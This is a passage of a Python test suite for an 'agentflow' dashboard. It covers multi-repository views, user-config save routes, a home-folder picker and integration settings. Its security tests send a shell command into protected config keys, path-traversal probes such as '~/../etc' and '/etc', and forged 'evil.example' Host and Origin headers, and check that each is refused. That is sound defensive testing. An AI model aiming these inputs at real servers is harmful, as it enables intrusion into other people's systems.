    assert escaped in texts[0] and "\x1b" not in "".join(texts)


def test_serve_workspace_announces_how_many_repositories_it_covers(ws_root, monkeypatch):
    ws_repo(ws_root, "b")
    contexts, settings, skipped = scanned()
    started = quiet_loops(monkeypatch)
    stop_at_once(monkeypatch)
    texts: list[str] = []
    dashboard.serve_workspace(contexts, settings, "127.0.0.1", 0, TOKEN, skipped=skipped, announce=texts.append)
    first, last = texts
    assert f"/#token={TOKEN}" in first and "2 repositories" in first and last == "dashboard stopped"
    assert started == ["_remind_loop", "_refresh_loop", "_graph_refresh_loop", "_rescan_loop"]

    started.clear()
    texts.clear()
    a = ws_root / "a"
    dashboard.serve(a, load_config_of(a), "127.0.0.1", 0, TOKEN, announce=texts.append)
    first, last = texts
    assert re.fullmatch(r"agentflow dashboard: http://127\.0\.0\.1:[0-9]+/#token=" + re.escape(TOKEN) + "\n"
                        r"Keep this URL private: the token lets anyone with it approve checkpoints\. "
                        r"Ctrl-C stops the server\.", first)
    assert last == "dashboard stopped"
    assert started == ["_remind_loop", "_refresh_loop", "_graph_refresh_loop"]  # one repository: no rescan


# --------------------------------------------------------------------------- merged and tagged views (W3)


def _all_rows(body: dict, *keys: str) -> list[dict]:
    return [row for key in keys for row in body[key]]


def test_with_several_repositories_the_legacy_inbox_merges_every_one_tagged(two):
    status, _, raw = two.dash.get("/api/inbox")
    body = payload(raw)
    assert status == 200 and body["errors"] == []
    assert set(body) == {"items", "watch", "recent", "counts", "errors"}
    ours = [i for i in body["items"] if i["run_id"] == two.a_run.id]
    assert len(ours) == 1 and ours[0]["repo"] == two.a.id
    rows = _all_rows(body, "items", "watch", "recent")
    assert rows and all(row["repo"] in {two.a.id, two.b.id} for row in rows)
    assert body["counts"]["approval"] >= 1


def test_with_several_repositories_the_legacy_agents_merge_every_one(two):
    from agentflow import workspace_view

    status, _, raw = two.dash.get("/api/agents")
    body = payload(raw)
    expect = workspace_view.merged_agents([two.a, two.b], datetime.now(dashboard.UTC))
    assert status == 200 and set(body) == set(expect)
    assert all(row["repo"] in {two.a.id, two.b.id} for row in _all_rows(body, "live", "exited"))
    assert body["errors"] == []


def test_scoped_inbox_and_agents_rows_carry_their_repo(two):
    status, _, raw = two.dash.get(at(two.a, "inbox"))
    body = payload(raw)
    assert status == 200 and body["items"] and "errors" not in body
    assert all(row["repo"] == two.a.id for row in _all_rows(body, "items", "watch", "recent"))
    status, _, raw = two.dash.get(at(two.b, "agents"))
    assert status == 200 and all(row["repo"] == two.b.id for row in _all_rows(payload(raw), "live", "exited"))


def test_the_workspace_routes_need_no_default(two, tmp_path):
    _b_pack(two, paths={"state_dir": str(tmp_path / "elsewhere")})  # B, the default, now names another runs directory
    assert two.dash.get("/api/board")[0] == 409
    status, _, raw = two.dash.get("/api/inbox")
    assert status == 200 and [i["run_id"] for i in payload(raw)["items"]] == [two.a_run.id]
    assert two.dash.get("/api/agents")[0] == 200
    stream = _open(two, "/api/events?all=1")
    try:
        two.a_run.emit("run_paused", by="in-a")
        (message,) = stream.wait(by("in-a"))
        assert message["repo"] == two.a.id
    finally:
        stream.close()


def test_the_merged_stream_opens_with_no_repository(empty_dash):
    conn = http.client.HTTPConnection("127.0.0.1", empty_dash.port, timeout=5)
    try:
        conn.request("GET", "/api/events?all=1", headers={"X-Agentflow-Token": TOKEN})
        response = conn.getresponse()
        assert response.status == 200 and response.getheader("Content-Type").startswith("text/event-stream")
        assert response.fp.readline() == b": connected\n"
    finally:
        conn.close()
    status, _, raw = empty_dash.get("/api/inbox")  # no contexts: not several, so the default's refusal answers
    assert status == 404 and payload(raw)["error"] == "no repository"
    assert empty_dash.get("/api/agents")[0] == 404


def _untagged(body: dict) -> None:
    assert "errors" not in body
    for row in _all_rows(body, *(k for k in ("items", "watch", "recent", "live", "exited") if k in body)):
        assert "repo" not in row


def test_a_one_repository_server_keeps_the_legacy_inbox_and_agents_untagged(dash, flow_repo):
    awaiting(flow_repo, "alpha")
    inbox = payload(dash.get("/api/inbox")[2])
    assert inbox["items"]
    _untagged(inbox)
    _untagged(payload(dash.get("/api/agents")[2]))
    only = repo_context.single_context(flow_repo.root, flow_repo.cfg)
    server = dashboard.make_workspace_server([only], repo_context.engine_user_settings(), "127.0.0.1", 0, TOKEN)
    thread = _serve(server)
    try:
        one = Dash(server, server.server_address[1], flow_repo)
        _untagged(payload(one.get("/api/inbox")[2]))
        _untagged(payload(one.get("/api/agents")[2]))
        assert payload(one.get("/api/inbox")[2])["items"]
        assert dashboard.several(server.snap) is False
    finally:
        server.close()
        thread.join(timeout=5)


def test_several_counts_every_context_whatever_its_state(two):
    snap = two.dash.server.snap
    assert dashboard.several(snap) is True
    only = dataclasses.replace(snap, repos={two.a.id: two.a})
    assert dashboard.several(only) is False
    bare = dataclasses.replace(two.b, cfg=None, runs=None, state="not_set_up")
    assert dashboard.several(dataclasses.replace(snap, repos={two.a.id: two.a, two.b.id: bare})) is True


def test_api_repos_counts_are_cached_between_requests(two, monkeypatch):
    calls: list[str] = []
    real = repo_context.counts
    monkeypatch.setattr(repo_context, "counts", lambda ctx: calls.append(ctx.id) or real(ctx))
    for _ in range(3):
        assert two.dash.get("/api/repos")[0] == 200
    assert sorted(calls) == sorted([two.a.id, two.b.id])  # read once each, not three times


# --------------------------------------------------------------------------- Your settings: /api/user-config (W4)


def user_get(dash) -> dict:
    status, _, body = dash.get("/api/user-config")
    assert status == 200, body
    return payload(body)


def user_save(dash, *changes: tuple[list, object], base: str | None = None, route: str = "save") -> tuple[int, dict]:
    """POST `changes` (`(key, value)` pairs) to `/api/user-config/<route>`, from the file's current hash unless
    `base` is given."""
    sha = base if base is not None else user_get(dash)["sha256"]
    status, _, body = dash.post(f"/api/user-config/{route}",
                                {"base_sha256": sha, "changes": [{"key": k, "value": v} for k, v in changes]})
    return status, payload(body)


def test_the_user_settings_answer_with_no_repository(empty_dash):
    data = user_get(empty_dash)
    assert data["sections"][0]["title"].startswith("Workspace")
    assert data["rescans"] is True and data["exists"] is False


def test_adding_a_root_on_an_empty_dashboard_writes_only_the_user_file_and_the_repository_appears(empty_dash,
                                                                                               tmp_path):
    a = ws_repo(tmp_path / "ws", "a")
    pack_before = (a / ".agentflow" / "config.yaml").read_bytes()
    status, data = user_save(empty_dash, (["workspace", "roots"], [str(tmp_path / "ws")]))
    assert status == 200, data
    assert data["ok"] is True and data["rescanned"] is True and data["restart"] == []
    rows = {row["id"]: row for row in payload(empty_dash.get("/api/repos")[2])["repos"]}
    assert rows[id_of(a)]["state"] == "live"
    saved = yaml.safe_load(layers.user_config_path().read_text(encoding="utf-8"))
    assert saved == {"workspace": {"roots": [str(tmp_path / "ws")]}}
    assert data["sha256"] == hashlib.sha256(layers.user_config_path().read_bytes()).hexdigest()
    assert (a / ".agentflow" / "config.yaml").read_bytes() == pack_before


@pytest.mark.parametrize("key", [["hitl", "notify"], ["agents", "claude", "user_settings"], ["dashboard", "host"],
                                 ["gates", "unit"], ["guardrails", "forbidden_paths"]])
def test_the_page_can_never_write_notify_user_settings_host_or_a_protected_key(dash, key):
    for route in ("save", "preview"):
        status, data = user_save(dash, (key, {"run": "touch /tmp/x"}), route=route)
        assert status == 400, (route, data)
        assert "not a personal setting" in data["error"]
    assert not os.path.lexists(layers.user_config_path())


def test_a_user_config_text_body_or_stale_sha_is_refused(dash):
    sha = user_get(dash)["sha256"]
    for route in ("save", "preview"):
        status, _, body = dash.post(f"/api/user-config/{route}", {"base_sha256": sha, "text": "dashboard: {}\n"})
        assert status == 400, body
        status, _, body = dash.post(f"/api/user-config/{route}", {"base_sha256": sha, "text": "x", "changes": []})
        assert status == 400, body
        assert dash.post(f"/api/user-config/{route}", {"changes": []})[0] == 400
        assert dash.post(f"/api/user-config/{route}", {"base_sha256": sha, "changes": {}})[0] == 400
        status, data = user_save(dash, (["dashboard", "done_shown"], 20), base="0" * 64, route=route)
        assert status == 409, data
    assert not os.path.lexists(layers.user_config_path())


def test_the_user_config_routes_answer_only_their_own_method(dash):
    status, _, _ = dash.post("/api/user-config", {})
    assert status == 404
    assert dash.get("/api/user-config/save")[0] == 404
    assert dash.get("/api/user-config/preview")[0] == 404
    assert dash.get("/api/user-config", token=None)[0] == 403  # the token is still checked first
    assert dash.post("/api/user-config/save", {}, token=None)[0] == 403


def test_user_config_is_not_a_repository_route(two):
    a = two.a.id
    status, _, body = two.dash.get(f"/api/repos/{a}/user-config")
    assert status == 404 and payload(body)["error"] == "not found"
    status, _, body = two.dash.post(f"/api/repos/{a}/user-config/save",
                                    {"base_sha256": hashlib.sha256(b"").hexdigest(),
                                     "changes": [{"key": ["dashboard", "done_shown"], "value": 20}]})
    assert status == 404 and payload(body)["error"] == "not found"
    assert two.dash.get(f"/api/repos/{a}/user-config/preview")[0] == 404
    assert not os.path.lexists(layers.user_config_path())


def test_a_user_save_reloads_every_repository_and_the_page_info(two):
    server = two.dash.server
    status, data = user_save(two.dash, (["defaults", "run_budget_usd"], 7))
    assert status == 200, data
    assert data["rescanned"] is False and data["restart"] == []
    status, data = user_save(two.dash, (["dashboard", "done_shown"], 25), base=data["sha256"])
    assert status == 200, data
    for ctx_id in (two.a.id, two.b.id):
        assert server.repos[ctx_id].cfg.defaults.run_budget_usd == 7
    assert payload(two.dash.get("/api/info")[2])["done_shown"] == 25
    assert server.snap.user.dashboard["done_shown"] == 25 and server.snap.user_error is None


def test_a_user_edit_that_breaks_a_live_repository_is_refused_naming_it(two):
    b_pack = pack.pack_config(two.b.repo)
    b_pack.write_text(yaml.safe_dump({**SPARSE_PACK, "agents": {**SPARSE_PACK["agents"], "codex": None}}),
                      encoding="utf-8")
    two.b.cfg = load_config_of(two.b.repo)
    assert "codex" not in two.b.cfg.agents
    status, data = user_save(two.dash, (["dashboard", "done_shown"], 20))
    assert status == 200, data
    path = layers.user_config_path()
    before = path.read_bytes()
    status, data = user_save(two.dash, (["agents", "codex", "models"], {"build": "x"}))
    assert status == 400, data
    assert data["error"] == "the change does not validate"
    named = [i for i in data["issues"] if i["level"] == "error" and i["message"].startswith(f"{two.b.name}:")]
    assert named, data["issues"]
    assert ".config-check-" not in json.dumps(data)
    assert path.read_bytes() == before
    assert not [f for f in path.parent.iterdir() if f.name.startswith(".config-")]


def test_a_cap_or_digest_change_needs_no_restart_and_no_rescan(two, dash, tmp_path):
    status, data = user_save(two.dash, (["workspace", "max_active_runs"], 2), (["workspace", "digest"], True))
    assert status == 200, data
    assert data["restart"] == [] and data["rescanned"] is False
    saved = yaml.safe_load(layers.user_config_path().read_text(encoding="utf-8"))
    assert saved == {"workspace": {"max_active_runs": 2, "digest": True}}
    status, data = user_save(two.dash, (["workspace", "roots"], [str(tmp_path)]), base=data["sha256"])
    assert status == 200, data
    assert data["rescanned"] is True
    status, data = user_save(dash, (["workspace", "max_active_runs"], 2), (["workspace", "digest"], True))
    assert status == 200, data
    assert data["restart"] == [] and data["rescanned"] is False


def test_a_depth_change_rescans_a_workspace_and_asks_a_single_repository_server_for_a_restart(two, dash):
    status, data = user_save(two.dash, (["workspace", "depth"], 2))
    assert status == 200, data
    assert data["rescanned"] is True and data["restart"] == []
    status, data = user_save(dash, (["workspace", "depth"], 3), base=data["sha256"])
    assert status == 200, data
    assert data["restart"] == ["workspace.depth"] and data["rescanned"] is False


def test_set_as_default_saves_the_repository_path_and_api_repos_names_it(two, monkeypatch):
    monkeypatch.setenv("HOME", str(two.a.repo.resolve().parent))

    def listed() -> dict:
        return payload(two.dash.get("/api/repos")[2])

    assert listed()["preferred"] is None
    status, _, body = two.dash.post("/api/user-config/default", {"repo": two.a.id})
    data = payload(body)
    assert status == 200, data
    assert data["ok"] is True and data["restart"] == [] and data["rescanned"] is False
    saved = yaml.safe_load(layers.user_config_path().read_text(encoding="utf-8"))
    assert saved == {"workspace": {"default": "~/" + two.a.repo.name}}
    assert listed()["preferred"] == two.a.id and two.dash.server.default == two.b.id  # the legacy routes stay put
    status, _, body = two.dash.post("/api/user-config/default", {"repo": None})
    assert status == 200, body
    assert listed()["preferred"] is None
    assert yaml.safe_load(layers.user_config_path().read_text(encoding="utf-8")) in (None, {}, {"workspace": {}})


def test_set_as_default_refuses_what_is_not_a_live_repository_of_the_server(two):
    before = layers.user_config_path().exists()
    for body, code in (({"repo": "nope-00000000"}, 404), ({"repo": ""}, 404), ({"repo": 3}, 400), ({}, 400),
                       ({"repo": two.a.id, "path": "/tmp"}, 400)):
        status, _, raw = two.dash.post("/api/user-config/default", body)
        assert status == code, (body, raw)
    assert two.dash.get("/api/user-config/default")[0] == 404
    assert two.dash.post(f"/api/repos/{two.a.id}/user-config/default", {"repo": two.a.id})[0] == 404
    two.dash.server.snap.repos[two.a.id].state = "not_set_up"
    try:
        status, _, raw = two.dash.post("/api/user-config/default", {"repo": two.a.id})
        assert status == 409, raw
    finally:
        two.dash.server.snap.repos[two.a.id].state = "live"
    assert layers.user_config_path().exists() is before


def test_a_port_or_a_workspace_change_on_a_single_repository_server_asks_for_a_restart(dash, tmp_path):
    before = dict(dash.server.repos)
    status, data = user_save(dash, (["dashboard", "port"], 7799), (["workspace", "roots"], [str(tmp_path)]))
    assert status == 200, data
    assert data["restart"] == ["dashboard.port", "workspace.roots"] and data["rescanned"] is False
    assert dash.server.repos == before
    assert all(dash.server.repos[key] is ctx for key, ctx in before.items())
    assert user_get(dash)["rescans"] is False


def test_a_user_save_and_a_rescan_never_lose_each_other(wsd, monkeypatch):
    server = wsd.server
    saved, answers = threading.Event(), []
    real_save, real_reconcile = config_edit.save_user, repo_context.reconcile
    sha = user_get(wsd.dash)["sha256"]

    def save_user(*args, **kwargs):
        out = real_save(*args, **kwargs)
        saved.set()
        return out

    def reconcile(current, found, **kwargs):
        built = real_reconcile(current, found, **kwargs)
        # the rescan read the user file before this point; a save lands before the scan publishes
        poster = threading.Thread(target=lambda: answers.append(user_save(wsd.dash, (["dashboard", "done_shown"], 9),
                                                                          base=sha)), daemon=True)
        poster.start()
        saved.wait(5)
        poster.join(timeout=0.5)  # a save that does not wait for the scan stores its settings here
        return built

    monkeypatch.setattr(config_edit, "save_user", save_user)
    monkeypatch.setattr(repo_context, "reconcile", reconcile)
    server.rescan()
    deadline = time.monotonic() + 5
    while not answers and time.monotonic() < deadline:
        time.sleep(0.01)
    assert answers and answers[0][0] == 200, answers
    assert server.snap.user.dashboard["done_shown"] == 9
    assert server.repos[wsd.id("a")].cfg.dashboard["done_shown"] == 9
    assert payload(wsd.dash.get("/api/info")[2])["done_shown"] == 9


def test_a_user_edit_that_fails_validate_in_a_live_repository_is_refused_naming_it(two):
    status, data = user_save(two.dash, (["defaults", "run_budget_usd"], 100))  # above the engine's hard limit
    assert status == 400, data
    assert data["error"] == "the change does not validate"
    named = [i for i in data["issues"] if i["level"] == "error" and i["path"] == "defaults.run_budget_hard_usd"
             and i["message"].startswith(f"{two.b.name}:")]
    assert named, data["issues"]
    assert ".config-check-" not in json.dumps(data)
    assert not os.path.lexists(layers.user_config_path())
    status, data = user_save(two.dash, (["defaults", "run_budget_usd"], 100), (["defaults", "run_budget_hard_usd"], 150))
    assert status == 200, data


def test_a_user_save_that_mends_a_broken_user_file_rescans_without_a_workspace_key(ws_root):
    server = dashboard.make_workspace_server([], repo_context.engine_user_settings(), "127.0.0.1", 0, TOKEN,
                                             user_error="the user config did not load")  # fixed by hand since
    thread = _serve(server)
    try:
        dash = Dash(server, server.server_address[1], None)
        status, data = user_save(dash, (["dashboard", "done_shown"], 20))
        assert status == 200, data
        assert data["rescanned"] is True
        assert server.snap.user_error is None and ws_root / "a" in [ctx.repo for ctx in server.live_contexts()]
    finally:
        server.close()
        thread.join(timeout=5)


def test_a_user_save_that_mends_a_repository_in_error_rescans_without_a_workspace_key(tmp_path):
    root = tmp_path / "ws"
    a = ws_repo(root, "a")
    write_sparse_pack(a, agents={**SPARSE_PACK["agents"], "codex": None})
    path = write_workspace(roots=[root])
    path.write_text(path.read_text(encoding="utf-8") + "agents: {codex: {models: {build: x}}}\n", encoding="utf-8")
    server = workspace_server()
    thread = _serve(server)
    try:
        assert server.repos[id_of(a)].state == "error"  # its pack has no codex for the user file's models
        dash = Dash(server, server.server_address[1], None)
        status, data = user_save(dash, (["agents", "codex", "models"], None))
        assert status == 200, data
        assert data["rescanned"] is True and server.repos[id_of(a)].state == "live"
    finally:
        server.close()
        thread.join(timeout=5)


# --------------------------------------------------------------------------- the folder picker's routes (SU4)


@pytest.fixture
def home_tree(tmp_path, monkeypatch) -> Path:
    """A home folder with `code/{a (pack), b, c/d}`, a hidden repository, a symlink and a file; `HOME` points at it."""
    home = tmp_path / "home"
    code = home / "code"
    ws_repo(code, "a")
    ws_repo(code, "b", with_pack=False)
    ws_repo(code / "c", "d", with_pack=False)
    ws_repo(home / ".hidden", "e", with_pack=False)
    (home / "link").symlink_to(code)
    (home / "notes.txt").write_text("x", encoding="utf-8")
    monkeypatch.setenv("HOME", str(home))
    return home


def test_the_folders_route_lists_under_home_only(dash, home_tree):
    status, _, body = dash.get("/api/user-config/folders?path=~")
    assert status == 200 and [e["name"] for e in payload(body)["entries"]] == ["code"]
    data = payload(dash.get("/api/user-config/folders?path=~/code")[2])
    assert [(e["name"], e["repo"], e["inside"]) for e in data["entries"]] == [("a", True, None), ("b", True, None),
                                                                             ("c", False, 1)]
    for bad in ("~/link", "~/.hidden", "~/../etc", "~/notes.txt", "~/code/", "~/%2E%2E", "~/a%00b", "~/%FF", "~/nope"):
        status, _, body = dash.get("/api/user-config/folders?path=" + bad)
        assert (status, payload(body)) == (404, {"error": "no such folder"}), bad
    for bad in ("/etc", "%2Fetc", "~root", "code"):
        status, _, body = dash.get("/api/user-config/folders?path=" + bad)
        assert (status, payload(body)) == (400, {"error": "path must be ~ or start with ~/"}), bad
    for query in ("", "path=~&path=~", "path=~&stat=2", "path=~&depth=0", "path=~&depth=5", "path=~&depth=x"):
        assert dash.get("/api/user-config/folders?" + query)[0] == 400, query
    assert payload(dash.get("/api/user-config/folders?path=~/code/a&stat=1")[2]) == {"found": None, "repo": True,
                                                                                    "pack": True}
    assert payload(dash.get("/api/user-config/folders?path=~/code&depth=1")[2])["found"] == 2


def test_the_folders_route_keeps_the_refusal_matrix(two, home_tree):
    url = "/api/user-config/folders?path=~/code"
    assert two.dash.get(url, token=None)[0] == 403
    assert two.dash.get(url, headers={"Host": "evil.example"})[0] == 403
    assert two.dash.get(url, headers={"Origin": "https://evil.example"})[0] == 403
    status, _, body = two.dash.post(url, {})
    assert (status, payload(body)) == (404, {"error": "not found"})
    assert two.dash.get(f"/api/repos/{two.a.id}{url[4:]}")[0] == 404
    answers = [two.dash.get(u)[2] for u in (url, url + "&stat=1", "/api/user-config/folders?path=~/nope",
                                            "/api/user-config/folders?path=/etc")]
    assert not any(str(home_tree).encode() in body for body in answers)


def test_folder_counts_apply_the_saved_exclude(dash, home_tree):
    url = "/api/user-config/folders?path=~/code"
    assert payload(dash.get(url)[2])["found"] == 3
    status, data = user_save(dash, (["workspace", "exclude"], ["d"]))
    assert status == 200, data
    assert payload(dash.get(url)[2])["found"] == 2


def test_the_user_config_lists_the_workspace_repositories_with_their_paths(two):
    rows = user_get(two.dash)["repos"]
    assert {row["id"] for row in rows} == {two.a.id, two.b.id}
    assert all(set(row) == {"id", "name", "path", "saved"} and row["saved"] is False for row in rows)
    status, _, body = two.dash.post("/api/user-config/default", {"repo": two.a.id})
    assert status == 200, body
    saved = {row["id"]: row for row in user_get(two.dash)["repos"]}
    assert [i for i, row in saved.items() if row["saved"]] == [two.a.id]
    assert saved[two.a.id]["path"] == dashboard.home_path(two.a.repo)
    assert all("path" not in row for row in payload(two.dash.get("/api/repos")[2])["repos"])


def test_the_user_preview_names_the_repositories_a_root_adds_and_drops(dash, home_tree):
    status, data = user_save(dash, (["workspace", "roots"], ["~/code"]), route="preview")
    assert status == 200, data
    assert (data["repos_added"], data["repos_dropped"]) == (["~/code/a", "~/code/b", "~/code/c/d"], [])
    status, data = user_save(dash, (["workspace", "roots"], ["~/code"]))
    assert status == 200, data
    status, data = user_save(dash, (["workspace", "roots"], None), route="preview")
    assert status == 200, data
    assert (data["repos_added"], data["repos_dropped"]) == ([], ["~/code/a", "~/code/b", "~/code/c/d"])


def test_cards_and_details_render_with_github_off(flow_repo):
    """A switch never takes a view down: with GitHub off the forge cannot be had, so the PR is text, not a link."""
    from agentflow import integrations, views

    run = flow_repo.new_run()
    run.emit("pr_opened", url="https://github.com/acme/repo/pull/42", key="ship/finish")
    flow_repo.cfg.switches = integrations.Switches(github=False, azure_devops=True)
    (card,) = views.board(flow_repo.root, flow_repo.cfg)["cards"]
    assert (card["pr_url"], card["pr_link"]) == ("https://github.com/acme/repo/pull/42", None)
    assert views.run_detail(run, flow_repo.cfg)["facts"]["pr_link"] is None
    assert [row["pr_link"] for row in views.metrics_view(flow_repo.root, flow_repo.cfg)["runs"]] == [None]
    flow_repo.cfg.switches = integrations.Switches(github=True, azure_devops=False)
    (card,) = views.board(flow_repo.root, flow_repo.cfg)["cards"]
    assert card["pr_link"] == "https://github.com/acme/repo/pull/42"


# --------------------------------------------------------------------------- integrations: the read side (issue-156, A2 C7)

AZURE_URL = "https://dev.azure.com/contoso/Fabrikam"
AZURE_ORIGIN = AZURE_URL + "/_git/repo"


def write_user(text: str) -> None:
    from conftest import user_config_file

    user_config_file().write_text(text, encoding="utf-8")


def azure_user(github: bool = True) -> None:
    write_user(f"github:\n  enabled: {str(github).lower()}\nazure_devops:\n  enabled: true\n  connections:\n"
               f"    - url: {AZURE_URL}\n      token: keychain\n")


def azure_repos(dash, monkeypatch) -> None:
    """`dash`'s repository becomes an Azure Repos one: the pair on its config and an Azure `origin`."""
    from agentflow import integrations, integrations_run

    monkeypatch.setattr(integrations_run, "_ORIGINS", {})  # the origin is read once per path per process
    run_git(dash.flow.root, "remote", "set-url", "origin", AZURE_ORIGIN)
    dash.server.cfg = dataclasses.replace(dash.server.cfg, hosts=integrations.Hosts("azure_repos", "azure_boards"))


def test_info_carries_integrations(dash):
    def shown() -> dict:
        return payload(dash.get("/api/info")[2])["integrations"]

    assert shown() == {"github": True, "azure_devops": False, "github_enterprise": False, "gitlab": False, "gitlab_enterprise": False}
    azure_user()
    assert shown() == {"github": True, "azure_devops": True, "github_enterprise": False, "gitlab": False, "gitlab_enterprise": False}  # no restart
    write_user("github:\n  enabled: false\nazure_devops:\n  enabled: true\n")
    assert shown() == {"github": False, "azure_devops": True, "github_enterprise": False, "gitlab": False, "gitlab_enterprise": False}
    write_user("github: [unclosed")  # a user file that cannot be read: the engine defaults
    assert shown() == {"github": True, "azure_devops": False, "github_enterprise": False, "gitlab": False, "gitlab_enterprise": False}


def test_backlog_parked(dash, monkeypatch):
    from agentflow.integrations import PARKED_LINE

    assert payload(dash.get("/api/board")[2])["parked"] is None
    azure_repos(dash, monkeypatch)  # Azure DevOps stays off
    assert payload(dash.get("/api/board")[2])["parked"] == PARKED_LINE["azure_devops"]
    azure_user()
    assert payload(dash.get("/api/board")[2])["parked"] is None  # a connection matches: usable


def test_start_refused_409(idash, monkeypatch):
    from agentflow.integrations import PARKED_LINE
    from agentflow.state import list_runs

    azure_repos(idash, monkeypatch)  # Azure DevOps stays off
    code, _, body = idash.post("/api/backlog/start", {"item": "issue:12"})
    assert code == 409 and payload(body) == {"error": PARKED_LINE["azure_devops"]}
    settle(idash)
    assert idash.fake.calls == [] and list_runs(idash.flow.root) == []  # nothing started, no card marked


def test_start_goes_on_for_a_usable_repository(idash):
    assert idash.post("/api/backlog/start", {"item": "issue:12"})[0] == 202
    settle(idash)


def test_github_off_hides_github_parts(idash, tmp_path):
    from agentflow.dashboard import refresh_once

    log = tmp_path / "gh.log"
    assert {"issue:12", "issue:14"} <= set(backlog_of(idash))
    write_user("github:\n  enabled: false\nazure_devops:\n  enabled: true\n")
    board = payload(idash.get("/api/board")[2])
    assert [c["key"] for c in board["backlog"] if c["kind"] in ("issue", "alert")] == []
    assert board["issues_note"] == "" and board["alerts_note"] == ""
    log.unlink(missing_ok=True)
    refresh_once(idash.server)
    assert not log.exists()  # no `gh` call: neither the issues, nor the alerts, nor anything else
    code, _, body = idash.post("/api/backlog/file", {"op": "add_issue", "number": "12", "sha256": "0" * 64})
    assert (code, payload(body)) == (404, {"error": "not found"})
    write_user("")  # GitHub on again: the issues come back with the next refresh
    refresh_once(idash.server)
    assert {"issue:12", "issue:14"} <= set(backlog_of(idash))


def test_a_refresh_with_github_off_syncs_no_issue_and_no_alert(idash, monkeypatch):
    from agentflow.dashboard import refresh_once

    seen = []
    monkeypatch.setattr(backlog, "refresh", lambda cfg, repo: seen.append((cfg.issues.sync_label, cfg.vuln.sync)))
    refresh_once(idash.server)
    write_user("github:\n  enabled: false\nazure_devops:\n  enabled: true\n")
    refresh_once(idash.server)  # `backlog.refresh` still runs (claims, the base branch), told to sync neither
    assert seen == [("agentflow", False), ("", False)]
    idash.flow.configure({"issues": {"sync_label": "agentflow"}, "vuln": {"sync": True}, "dashboard": {"backlog": None}})
    idash.server.cfg = idash.flow.cfg
    monkeypatch.setattr(backlog, "sync_alerts", lambda cfg, repo: pytest.fail("Dependabot sync with GitHub off"))
    monkeypatch.setattr(backlog, "sync_issues", lambda cfg, repo: pytest.fail("issue sync with GitHub off"))
    refresh_once(idash.server)  # a pack with no backlog block calls neither


def integration_lines(*lines) -> None:
    from agentflow import integrations_view

    path = integrations_view.log_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("".join(line if isinstance(line, str) else json.dumps(line) + "\n" for line in lines),
                    encoding="utf-8")


def test_user_config_integrations_object(dash, gh, tmp_path, monkeypatch):
    monkeypatch.setenv("HOME", str(tmp_path))  # the fake keychain tools write under it
    keychain = tmp_path / ".fake-keychain" / "calls.jsonl"

    def asked() -> dict:
        status, _, body = dash.get("/api/user-config")
        assert status == 200
        return payload(body)["integrations"]

    github = asked()["github"]  # GitHub on: one bounded `gh auth status`
    assert github["enabled"] is True and github["gh"] in ("signed_in", "signed_out", "no_gh")
    assert github["gh"] == "signed_in" and [json.loads(line) for line in gh.read_text().splitlines()] == [["auth", "status"]]
    monkeypatch.setenv("FAKE_GH_FAIL", "1")
    assert asked()["github"]["gh"] == "signed_out"
    assert asked()["azure_devops"] == {"enabled": False, "connections": []}

    write_user("github:\n  enabled: false\nazure_devops:\n  enabled: true\n  connections:\n"
               f"    - url: {AZURE_URL}\n      token: keychain\n    - url: https://dev.azure.com/other\n      token: file\n"
               "      git_auth: pat\n    - url: not-a-url\n")
    gh.unlink()
    integration_lines(
        {"event": "ado_token_replaced", "org": "contoso", "at": "2026-12-01T10:00:00+00:00", "scopes": ["Code", "Build"]},
        "this is not json\n",
        {"event": "ado_connection_tested", "org": "contoso", "at": "2026-12-02T10:00:00+00:00", "ok": True,
         "scopes": ["Code", "Build", "Work Items", "<b>x</b>"]},
        {"event": "ado_token_replaced", "org": "other", "at": "2026-12-03T10:00:00+00:00", "scopes": ["Code"]},
        {"event": "ado_token_removed", "org": "other", "at": "2026-12-04T10:00:00+00:00"},
        [1, 2, 3])
    answer = asked()
    assert answer["github"] == {"enabled": False, "gh": None} and not gh.exists()  # GitHub off: `gh` never runs
    assert answer["azure_devops"] == {"enabled": True, "connections": [
        {"index": 0, "url": AZURE_URL, "token": "keychain", "git_auth": "credential_manager", "stored": True,
         "checked_at": "2026-12-02T10:00:00+00:00", "scopes": ["Code", "Build", "Work Items"], "probed": None,
         "organization": "contoso", "project": "Fabrikam", "hostname": "dev.azure.com", "repos": []}, {"index": 1,
         "token": "file", "url": "https://dev.azure.com/other", "git_auth": "pat", "stored": False, "checked_at": None,
         "scopes": None, "probed": None, "organization": "other", "project": None, "hostname": "dev.azure.com", "repos": []}]}
    assert not keychain.exists()  # the page's facts come from the log, never from the keychain
    write_user(f"github:\n  enabled: true\nazure_devops:\n  enabled: false\n  connections:\n    - url: {AZURE_URL}\n")
    assert (off := asked()["azure_devops"])["enabled"] is False and [c["url"] for c in off["connections"]] == [AZURE_URL]


def test_the_integrations_log_is_untrusted(tmp_path):
    from agentflow import integrations_view

    assert integrations_view.read_log() == []  # no file
    path = integrations_view.log_path()
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(b'{"event": "ok"}\n\xff\xfe not utf-8\n[1]\n"text"\n' + b"[" * 100000 + b'\n{"event": "two"}\n')
    assert integrations_view.read_log() == [{"event": "ok"}, {"event": "two"}]
    path.unlink()
    path.symlink_to(tmp_path)  # a symlink, and then a folder: both read as no log
    assert integrations_view.read_log() == []


def test_refresh_with_github_off_imports_no_github_module(dash):
    """With GitHub off, a refresh, `status` and the read routes never load a GitHub module (a process with no
    `gh` should not even import it)."""
    write_user("github:\n  enabled: false\nazure_devops:\n  enabled: true\n")
    code = (
        f"import sys, threading, http.client, json; sys.path.insert(0, {str(AGENTFLOW.parent)!r})\n"
        "from pathlib import Path\n"
        "from agentflow import dashboard, flow\n"
        "from agentflow.config import load_config\n"
        "repo, cfg_path = Path(sys.argv[1]), Path(sys.argv[2])\n"
        "server = dashboard.make_server(repo, load_config(cfg_path), '127.0.0.1', 0, 'k' * 40)\n"
        "dashboard.refresh_once(server)\n"
        "threading.Thread(target=server.serve_forever, daemon=True).start()\n"
        "for path in ('/api/info', '/api/board', '/api/repos'):\n"
        "    conn = http.client.HTTPConnection('127.0.0.1', server.server_address[1], timeout=20)\n"
        "    conn.request('GET', path, headers={'X-Agentflow-Token': 'k' * 40})\n"
        "    response = conn.getresponse()\n"
        "    assert response.status == 200, (path, response.status, response.read())\n"
        "    response.read()\n"
        "server.close()\n"
        "if flow.main(['status', '--config', str(cfg_path)]) != 0:\n"
        "    raise SystemExit('status failed')\n"
